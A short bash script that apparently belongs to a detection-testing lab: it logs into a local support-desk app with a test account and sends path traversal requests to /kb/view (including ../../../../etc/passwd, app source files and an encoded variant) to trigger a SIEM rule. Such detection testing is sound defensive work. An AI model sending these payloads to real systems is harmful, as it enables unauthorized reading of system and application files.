#!/usr/bin/env bash
# Attack 03: path traversal (plan docs/attack-plans/03-path-traversal.md).
# Target: the local dockerized instance only. Read-only, educational use.
#
# Usage: scripts/attacks/03-path-traversal.sh [base_url]

set -euo pipefail

BASE_URL="${1:-http://localhost:3000}"
IP="198.51.100.23"
COOKIES="$(mktemp)"
trap 'rm -f "$COOKIES"' EXIT

view () { curl -s -o /dev/null -w "  %-40s HTTP %{http_code}\n" \
  -H "X-Forwarded-For: $IP" -b "$COOKIES" -G "$BASE_URL/kb/view" --data-urlencode "doc=$1"; }

echo "Attack 03 - path traversal on /kb/view (srcip $IP)"

curl -s -o /dev/null -c "$COOKIES" -H "X-Forwarded-For: $IP" \
  -d 'email=jdupont@supportdesk.local&password=User_123' "$BASE_URL/login"

echo "1. App files outside public/kb -> rule 100300"
view "../../package.json"
view "../../app.js"

echo "2. Leave the app directory -> rule 100300"
view "../../../../etc/passwd"

echo "3. Encoded traversal -> rule 100300"
view "%2e%2e/%2e%2e/package.json"

echo "Done. Expected: 100300 (level 7) on each, matched on the doc field."
